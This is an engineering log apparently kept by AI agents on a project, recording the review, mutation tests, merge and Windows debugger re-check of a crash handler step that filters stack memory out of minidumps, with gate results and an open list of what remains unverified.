**Review and fixes.** Three Opus reviewers, each with its own lens (the test and the documents; the handler; the filter), read the step at `5e4229d2` against `e729f59f`: "accept after fixes", "accept", "accept after fixes"; no blocking finding, 4 should-fix, 15 minor. [F] decided each finding: A1 to A7 (the filter), B1 to B6 (the handler), C1 to C5 (the test), D1 to D4 (the documents). The builder applied them (`f172fe75`, `f1915e26`). One Opus reviewer checked the fix: "accept after fixes", 3 should-fix, 4 minor. The builder closed the three should-fix findings (`61ec08e2`): a case for two stacks that overlap seen from the other thread, second runs over an unaligned stack and over small pieces that must clear nothing, and a sentence of the release note that said as fact that the dump holds every call stack. It also closed three of the four minor ones: the case of a 3-byte exception stream now names a real thread id, and two comments were corrected (the free disk space of the temporary file, and what the limits of 4096 bound). Left open: the close-to-rename window under "Known and left open".

**Mutations.** 73, each applied to copies of the sources at `61ec08e2` and built with `g++ -O1 -Wall -Wextra -Werror` (two of them under ASan and UBSan): 70 fail a case or a sanitizer. Among them, the rule of ruling 72 (d) that kept a range inside a module fails `the range inside a module is zero (a module image also holds data)`. Three survive. D and E each remove the check of one list stream, which the check of its directory entry already covers; with both removed and the directory check too (DE+N1), a case fails. R5 narrows the protection of a module name only for a name of 64 KiB or more.

**Hostile dumps.** The reviewers' dumps H1 and H1b (a stack over the exception stream; a range to clear over a module name and the system-info stream) and H3 and H3b (overlapping stacks) are refused with no byte changed. H2 (a module list that covers 2^40 bytes) and H7 (a data range inside a module image) are refused in the reviewers' form; in a form with valid module names H2 is filtered with none of its 8 design words left, and H7 with the data range set to zero.

**Gates** (on `61ec08e2`, Linux aarch64, GCC 13, in the step's worktree; 312 tests registered, 283 run, as before):

- `ctest -R crash_dump`: `cryostudio::crash_dump` passed and printed the two lines above.
- `gates.sh <worktree> native`: `native build OK`, `100% tests passed, 0 tests failed out of 283`, `native ctest gate PASSED`.
- `wincross.sh <worktree>`: `wincross compile check PASSED`, run after the last change of a source. Its log shows `crash_handler.cpp` and `crash_dump_test.cpp` built again, and no line with `warning`.
- A build of `crash_dump_test.cpp`, `crash_handler.cpp` and `minidump_reader.cpp` alone with `-std=c++20 -O1 -g -fsanitize=address,undefined -fno-sanitize-recover=all -Wall -Wextra -Werror -Wconversion -Wsign-conversion`: no warning; the run exits 0 and prints both lines.
- `gates:web`: not run (ruling 47); no file under `src/`, `validation/`, `scripts/` or the package files changed.

**Documents.** `docs/RELEASE-NOTES.md` (the entry of 1A.10 under "Unreleased", which now covers 1A.11 too) and `native/apps/cryostudio/README.md` (the crash recovery paragraph) say: in the first run of the test on a Windows machine, Windows' own filter flag alone left a test pattern in the stack memory; what the app's filter keeps and clears; what stays, the registers of every thread included; that no minidump is written when the app cannot filter it; that the dump is meant to still give each thread's call stack, which has not been checked in a debugger; and that the app's filter has not yet run on Windows. No comment, document or test of the step names a Windows version or says which thread raised the exception.

**Known and left open** (ruling 74 (f)). The registers of every thread stay, the floating-point and vector registers included; that is the owner's to accept. A stack word that equals an address inside a module or a stack stays. The unfiltered bytes are in the temporary file while the handler runs; the disk space of a deleted file is not overwritten, and a stop of the system while its handle is open leaves the file until the next start of the app. A second instance that starts between another instance's close and rename of its `.part` file can delete it; that instance then keeps no dump, and its `minidump:` line says that the rename failed. A dump over 64 MiB is not kept.

**Owed by the Windows machine** (handoff, "After wave 31, for the Windows machine", the re-check):

- A build with GCC 16.1 and warnings as errors.
- `ctest --test-dir build\dev-w64devkit-full -R "cryostudio::crash_dump" --output-on-failure -V`, with the lines `crash_dump: 23 Windows cases ran and pass` and `crash_dump: dump types, minidump reading, refusals, byte search, patterns and the app's stack filter pass`.
- That a real dump of type 0x1028 written by dbghelp is not refused by the filter.
- `.ecxr`, `k` and `~*k` in `cdb` or WinDbg on a dump that the app filtered.
- The handler's files at run time: no `.dmp.tmp` and no `.dmp.part` left after a crash, and the removal at start.
- The whole battery on the merged tree.

Not verified here: anything on Windows, the 23 Windows cases among them; a build with GCC 16.1; whether a real dump of type 0x1028 has the layout that the filter accepts (no stream 8 or 9, each stack in the memory list as the same file bytes as its thread's stack descriptor, no stack or range to clear over a stream or a module's records); whether `MiniDumpWriteDump` takes a handle opened with share mode 0 and `FILE_FLAG_DELETE_ON_CLOSE`, which its page does not say; where it leaves the file position (the read starts at 0); whether a call stack can be rebuilt from a filtered dump; the close-to-rename window between two instances, which was read in the code and not run. The builder of the fixes did not fetch Microsoft's pages on `MoveFileExA` or on `CreateFileA` with `DELETE`.

### Wave 32: step 1A.11 merged (2026-12-10, Linux aarch64)

Step 1A.11 is merged into `agent/e17/wave30` as `c13d9a26` (ruling 74), on top of `5538cd37`, which holds rulings 71 to 73 and no code. The step's own entry is above. Before these two commits the tip of the branch was `e729f59f`, the commit that the Windows session built on 2026-12-10, as relayed (ruling 72). No pull request is open, no CI ran, and nothing is merged into the integration, preview or release branch (ruling 61 (m)).

Gates, Linux aarch64, GCC 13 (312 tests registered; the 29 `spirv_current::*` tests are disabled on Linux, so 283 run):

| Tree | Native and cross-compile | Web |
|---|---|---|
| Step 1A.11 `61ec08e2` (the builder, after the second review) | native `100% tests passed, 0 tests failed out of 283`; cross-compile `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `c13d9a26`, which holds `61ec08e2` | The native gate gives `100% tests passed, 0 tests failed out of 283`, and the cross-compile gate gives `wincross compile check PASSED`. | not run (ruling 47) |

Against `5538cd37` the merge changes `docs/RELEASE-NOTES.md` and five files under `native/apps/cryostudio/`: `README.md`, `crash_handler.cpp`, `crash_handler.hpp`, `minidump_stack_filter.hpp` (new) and `tests/crash_dump_test.cpp`. `crash_handler.cpp` is compiled into the app and into `cryostudio_crash_dump_test`, `cryostudio_e16_defaults_test`, `cryostudio_coolant_preview_test` and `cryostudio_solver_thread_test`, and the app calls `installCrashHandler` at every start. The commits after `c13d9a26` change only the records and the handoff document.

Who did what:

- An Opus agent did the research, with Microsoft's pages quoted, and built the step in a second round (`3cd23236`, `5e4229d2`). Three Opus reviewers with different lenses reviewed it and built hostile dumps and mutations in scratch folders. [F] decided every finding in writing. An Opus builder applied the decisions in two passes (`f172fe75` and `f1915e26`, then `61ec08e2`), and an Opus reviewer checked the first pass.
- [F] read the diff of the closing pass and the gate logs at `61ec08e2`, accepted the step on the Linux side, merged it and ran the gates on the merged tree. It wrote no code of the step.

For the Windows machine: the handoff document, "After wave 31, for the Windows machine", the re-check of step 1A.11, with the whole battery.

Not verified here: anything on Windows. None of the step's Windows code has run, and only mingw-w64 GCC 13 has compiled it, never the GCC 16.1 that ships. So nothing yet says that the Windows code works: the build with warnings as errors, the 23 Windows cases, a real dump of dbghelp under the new rules, a call stack from a filtered dump in a debugger, and the handler's file steps at run time are all owed (ruling 74 (g)).

### After wave 32: the re-check of step 1A.11 on Windows (2026-12-11)

The session on the i9-10900K that calls itself "E19 worker - 10900K (Windows)" ran the re-check of step 1A.11 that the handoff document describes ("After wave 31, for the Windows machine") at `b88249c91c8b1c7f1f777a746939ecc8265b8279`, then the tip of `agent/e17/wave30`, which holds the merge `c13d9a26`; the commits after `c13d9a26` change only the records. It pushed its report and logs to a branch of its own, `agent/10900k/e17-1a11-recheck`, at `5dc5b7c54ebb26c514c7bf199dbd3107f073ba7e`: one commit on top of `b88249c9` that only adds files under `docs/evidence/e17-1a11-windows-recheck/` (`README.md`, its report; `configure.log`, `build.log`, `ctest-crash-dump.log`, `ctest-battery.log`, `cdb.log`, `byhand.log`; and a `.gitattributes`). The logs have CRLF line endings. Read them with `git show origin/agent/10900k/e17-1a11-recheck:docs/evidence/e17-1a11-windows-recheck/<file>`. Every line quoted below is taken from a log, with its CR removed. Nothing of the re-check ran on the Linux machine. Rulings: E17 74 (g), what was owed, and 75, this result.

**What ran.**

| What | The log shows | Time |
|---|---|---|
| Configure, `cmake --preset dev-w64devkit-full` | `configure.log`: `-- The CXX compiler identification is GNU 16.1.0`, `-- cryo: CRYO_GIT_SHA = b88249c91c8b1c7f1f777a746939ecc8265b8279` | `-- Configuring done (4.3s)`, `-- Generating done (0.5s)` |
| Build, `ninja -C build\dev-w64devkit-full` | `build.log`: last line `[993/993] Linking CXX static library libimplot.a`; no line with `warning:` and none with `error`; the seven lines that contain "warning" are file names, such as `warnings_registry.cpp` | not in the log; 324.2 s by the Windows session's report |
| `ctest --test-dir build\dev-w64devkit-full -R "cryostudio::crash_dump" --output-on-failure -V` | `ctest-crash-dump.log`: `crash_dump: 23 Windows cases ran and pass`, `crash_dump: dump types, minidump reading, refusals, byte search, patterns and the app's stack filter pass`; no line with `FAIL` or `LEAK` | `Passed    0.22 sec` |
| The whole battery, `ctest --test-dir build\dev-w64devkit-full --output-on-failure` | `ctest-battery.log`: `100% tests passed, 0 tests failed out of 312`; 312 lines `Passed`, none failed, skipped or not run | `Total Test time (real) = 470.20 sec` |
| `cdb -z <dmp> -c ".ecxr; k; ~*k; q"` on two dumps | `cdb.log`: `Microsoft (R) Windows Debugger Version 10.0.28000.2705 AMD64`, `cdb exit 0` for each dump | not in the log |
| The handler's files, by hand | `byhand.log`: `exists before: False False`, then `child exit -524181238` for each of the three children | not in the log |

The commands in the first column are those of the handoff; that they ran as written is the Windows session's report. The logs do not print them, except `cdb.log`, which prints `cdb: Reading initial command '.ecxr; k; ~*k; q'`. The tree builds its own code with `-Wall -Wextra -Werror` (`native/cmake/Warnings.cmake` at `b88249c9`); ninja does not print the flags. `cdb.log` prints the system of the dumps as `Windows 10 Version 19044 MP (20 procs) Free x64`.

**The `cryostudio::crash_dump` run** (`ctest-crash-dump.log`, the lines that matter):

```text
244: crash_dump: filtered report says: minidump: C:\Users\ADMINI~1\AppData\Local\Temp\cryo-crash-dump-18484-1192398375\filtered\CryoStudio\crashes\crash-20261211-020656-18792.dmp (written; filtered by the app: 497 stack words kept, 1075 non-zero stack words cleared, 621 other non-zero bytes cleared; 3 threads, 13 modules)
244: crash_dump: filtered dump C:\Users\ADMINI~1\AppData\Local\Temp\cryo-crash-dump-18484-1192398375\filtered\CryoStudio\crashes\crash-20261211-020656-18792.dmp is 32874 bytes, flags 0x1028, 13 streams
244: crash_dump: filtered dump stacks: 3 threads, 13 modules (0 ignored), 257 words into a module, 240 into a stack, 2182 zero, 0 other
244: crash_dump: filtered dump thread 0 (id 0x1604): 251 words into a module, 232 into a stack, 1950 zero, 0 other
244: crash_dump: filtered dump: the exception stream names thread 0 (id 0x1604)
244: crash_dump: library dump C:\Users\ADMINI~1\AppData\Local\Temp\cryo-crash-dump-18484-1192398375\library\CryoStudio\crashes\crash-20261211-020656-20624.dmp is 32874 bytes, flags 0x1028, 13 streams
244: crash_dump: the library alone left S in the dump (16 of 16 32-byte pieces of S found, Flags 0x1028)
244: crash_dump: control dump C:\Users\ADMINI~1\AppData\Local\Temp\cryo-crash-dump-18484-1192398375\control\CryoStudio\crashes\crash-20261211-020656-16908.dmp is 105330 bytes, flags 0x1060, 13 streams
244: crash_dump: 23 Windows cases ran and pass
244: crash_dump: dump types, minidump reading, refusals, byte search, patterns and the app's stack filter pass
1/1 Test #244: cryostudio::crash_dump ...........   Passed    0.22 sec
```

Threads 1 and 2 each read `3 words into a module, 4 into a stack, 116 zero, 0 other`. The filtered dump is a real dump of dbghelp that the app's filter accepted: the report says `written; filtered by the app`, with 0 modules ignored and 0 other words. The line on S checks nothing; it records that the library alone left all 16 pieces of S, as in the first run (ruling 72). The first run at `e729f59f` had 31192 bytes for the filtered dump and 102447 for the control dump, as relayed (ruling 72); here they are 32874 and 105330.

**The debugger check** (`cdb.log`). The two dumps are the filtered dump of `byhand.log` (`crash-20261211-021510-27212.dmp` in `cryo-1a11-dump`) and a dump of the "library" child (`crash-20261211-021510-14560.dmp` in `cryo-1a11-libdump`), whose `minidump:` line ends `(written; not filtered by the app: test seam)`. The scratch dump of the first run no longer existed, so the "library" dump stood in for it, as the handoff allowed; that the first dump was gone is the Windows session's report. The filtered dump, as cdb loads it and then from `.ecxr; k` and `~*k` (other lines left out):

```text
(6a4c.2d34): Unknown exception - code e0c1a10a (first/second chance not available)
For analysis of this file, run !analyze -v
ntdll!NtGetContextThread+0x14:
00007ffb`19e8eef4 0000            add     byte ptr [rax],al ds:00000000`000000f2=??
KERNELBASE!RaiseException+0x69:
00007ffb`1776cd29 0000            add     byte ptr [rax],al ds:00007ff7`800de600=??
Child-SP          RetAddr               Call Site
00000000`005ffa10 00007ff7`7fba15ff     KERNELBASE!RaiseException+0x69
00000000`005ffaf0 00007ff7`7fca33ab     cryostudio_crash_dump_test+0x15ff
00000000`005ffd30 00007ff7`7fba10da     cryostudio_crash_dump_test+0x1033ab
00000000`005ffe60 00007ff7`7fba1456     cryostudio_crash_dump_test+0x10da
00000000`005fff00 00007ffb`18357034     cryostudio_crash_dump_test+0x1456
00000000`005fff30 00007ffb`19e426a1     kernel32!BaseThreadInitThunk+0x14
00000000`005fff60 00000000`00000000     ntdll!RtlUserThreadStart+0x21

.  0  Id: 6a4c.2d34 Suspend: 0 Teb: 00000000`002e0000 Unfrozen
Child-SP          RetAddr               Call Site
00000000`005fb3f8 00000000`00000000     ntdll!NtGetContextThread+0x14

   1  Id: 6a4c.bb4 Suspend: 0 Teb: 00000000`002e2000 Unfrozen
Child-SP          RetAddr               Call Site
00000000`00a6fc28 00007ffb`19e42e17     ntdll!ZwWaitForWorkViaWorkerFactory+0x14
00000000`00a6fc30 00007ffb`18357034     ntdll!TpReleaseCleanupGroupMembers+0x747
00000000`00a6ff30 00007ffb`19e426a1     kernel32!BaseThreadInitThunk+0x14
00000000`00a6ff60 00000000`00000000     ntdll!RtlUserThreadStart+0x21

   2  Id: 6a4c.1cac Suspend: 0 Teb: 00000000`002e4000 Unfrozen
Child-SP          RetAddr               Call Site
00000000`0142fc28 00007ffb`19e42e17     ntdll!ZwWaitForWorkViaWorkerFactory+0x14
00000000`0142fc30 00007ffb`18357034     ntdll!TpReleaseCleanupGroupMembers+0x747
00000000`0142ff30 00007ffb`19e426a1     kernel32!BaseThreadInitThunk+0x14
00000000`0142ff60 00000000`00000000     ntdll!RtlUserThreadStart+0x21
```

The library-only dump, the lines that differ in kind:

```text
(38e0.1324): Unknown exception - code e0c1a10a (first/second chance not available)
ntdll!NtGetContextThread+0x14:
00007ffb`19e8eef4 c3              ret
KERNELBASE!RaiseException+0x69:
00007ffb`1776cd29 0f1f440000      nop     dword ptr [rax+rax]
.  0  Id: 38e0.1324 Suspend: 0 Teb: 00000000`0030a000 Unfrozen
Child-SP          RetAddr               Call Site
00000000`005fb3f8 00000000`00000000     ntdll!NtGetContextThread+0x14
```

- Both dumps give the same frames: 7 for the exception context, 4 each for threads 1 and 2, and one for thread 0. The frames in the test executable show as offsets, such as `cryostudio_crash_dump_test+0x15ff`, without names.
- Thread 0 shows a single frame under `~*k`, `ntdll!NtGetContextThread+0x14`, in the filtered dump and in the library-only dump alike. It is the thread of the exception: the exception line names `6a4c.2d34`, and so does the line of thread 0. Its full stack is what `.ecxr` and `k` show for the exception. The Windows session's `README.md` calls thread 0 "the dumping thread".
- In the filtered dump the code bytes at the instruction pointer read as zero (`0000`), both at `ntdll!NtGetContextThread+0x14` and at `KERNELBASE!RaiseException+0x69`, where the library-only dump shows `c3` and `0f1f440000`. The app's filter sets memory outside the stacks to zero, and the frames do not change.

**The handler's files** (`byhand.log`). The first listing of the filtered folder holds `crash-20261211-021510-27212.dmp` (32874 bytes) and `crash-20261211-021510-27212.txt` (818 bytes) and nothing else, so no `.dmp.tmp` and no `.dmp.part`. Its `minidump:` line ends `(written; filtered by the app: 497 stack words kept, 1058 non-zero stack words cleared, 621 other non-zero bytes cleared; 3 threads, 13 modules)`. Before the second child the folder also holds `crash-leftover.dmp.part`, `crash-leftover.dmp.tmp` and `crash-leftover.txt`, each of 0 bytes. After it, `crash-leftover.dmp.tmp` and `crash-leftover.dmp.part` are gone, `crash-leftover.txt` is still there, and there is one more pair, `crash-20261211-021527-3168.dmp` (32874 bytes) and `crash-20261211-021527-3168.txt` (816 bytes). The new `minidump:` line ends `(written; filtered by the app: 488 stack words kept, 1071 non-zero stack words cleared, 621 other non-zero bytes cleared; 3 threads, 13 modules)`.

**The battery** (`ctest-battery.log`). The tests that "After wave 29" and "After wave 30" of the handoff name, and two more, all `Passed`: `gpu::plate_couple_parity` 19.28 s, `gpu::plate_couple_cheb_parity` 19.59 s, `gpu::window_lifecycle` 9.17 s, `cryostudio::e16_defaults` 136.05 s, `plate::adaptive_plate` 5.37 s, `cryostudio::help_docs` 0.13 s, `cryostudio::document_session` 5.45 s, `cryostudio::plate_panel_model` 0.92 s, `plate::singlephase_golden_test` 0.13 s, `cryostudio::plate_e2e_generator` 2.77 s, `cryostudio::plate_e2e_generator_mesh` 0.21 s, and `cryostudio::crash_dump` 0.19 s. The label lines:

```text
adaptive       = 138.61 sec*proc (10 tests)
app            = 214.27 sec*proc (163 tests)
coolprop       = 287.81 sec*proc (47 tests)
coupled        =  99.75 sec*proc (10 tests)
cpu            = 371.89 sec*proc (221 tests)
cycle          =   0.03 sec*proc (1 test)
determinism    =   0.14 sec*proc (5 tests)
golden         =  14.11 sec*proc (5 tests)
gpu            =  57.95 sec*proc (20 tests)
plate          = 140.05 sec*proc (62 tests)
props          =   0.20 sec*proc (2 tests)
shader         =   0.29 sec*proc (30 tests)
smoke          =   0.12 sec*proc (1 test)
```

**Who did what.**

- The Windows session ran everything above on the i9-10900K, in the worktree `D:\thermetery-wt-e17-w31` (`configure.log`), wrote `README.md`, and pushed the branch. It first wrote that it would not start without the owner's words in its own chat, and asked its owner. It started, as it reports, on the owner's words there, which it read as covering the Linux session's request: "You need to work with the Spark, and you have my permission to send messages directly".
- The Linux session's first push of `agent/e17/wave30` and `agent/e17/1a.11-crash-dump-own-filter`, on 2026-12-10, was refused by its own permission check before the command ran. It did not retry and asked the owner. On 2026-12-11 the owner set its goal, in full: "finish E19, commit as push as needed. You have my permission, so please don't stop and ask to push. You need to work with the Windows machine in conjunction". It then pushed `agent/e17/wave30` at `b88249c91c8b1c7f1f777a746939ecc8265b8279` and `agent/e17/1a.11-crash-dump-own-filter` at `61ec08e229e51ee4939f0f43348c3f4147daad2f` with plain pushes, read back with `git ls-remote`. No pull request, no CI. It told the Windows session, by a direct message, the commit and where the re-check is written, and suggested that it run it while its machine waited for E19 step W4. It gave it no permission.
- The report came back by a direct message between the two sessions, not through the owner, with the name and commit of the evidence branch.
- [F] fetched the evidence branch and read, itself: `ctest-crash-dump.log` whole, the summary and label lines of `ctest-battery.log`, the compiler identification in `configure.log`, the lines of `build.log` that contain "warning", the frame lines of `cdb.log`, and `byhand.log`. The agent that wrote this entry for [F] read the seven files whole and took every quoted line from them.

**Not verified here.**

- Only in the Windows session's message or its `README.md`, in no log: that `git merge-base --is-ancestor` for `c13d9a26` exited 0; that the worktree was new, detached and clean, with no stash; that the build folder did not exist before the configure, and the date of its `build.ninja`; the exit codes of the configure and of ninja, and the 324.2 s of the build; the machine (CPU downclocked, `NVIDIA TITAN RTX`, driver 621.24), CMake 4.3.2 and Ninja 1.13.2; that the logon session was the console session and Active before and after the battery, and the times of the battery; that no other build or battery ran on the machine; that the scratch dump of the first run was gone; that `_NT_SYMBOL_PATH` held only the build's folder and no symbol server was contacted; and that the app with PID 10160 was running before the re-check from the build folder of another worktree and was left alone.
- Nobody on the Linux machine has checked the logs against the machine they came from.
- What the result does not show (ruling 75 (d)): the registers of every thread stay in the dump, the floating-point and vector registers included, and whether they may is the owner's, not answered; a stack word that equals an address inside a module or a stack stays; the unfiltered bytes are in a temporary file while the handler runs; the close-to-rename window between two instances; the failure paths of the handler's file steps, which cannot be reached without a change to the code; a dump over 64 MiB; and the checks by hand and in a window under "After wave 29" and "After wave 30" of the handoff, which are still owed and are not part of this re-check.
- The push of `preview/plate-lab-redesign` still waits for the owner (rulings 69 (c) and 70 (d)), and [F] asks the owner before it.
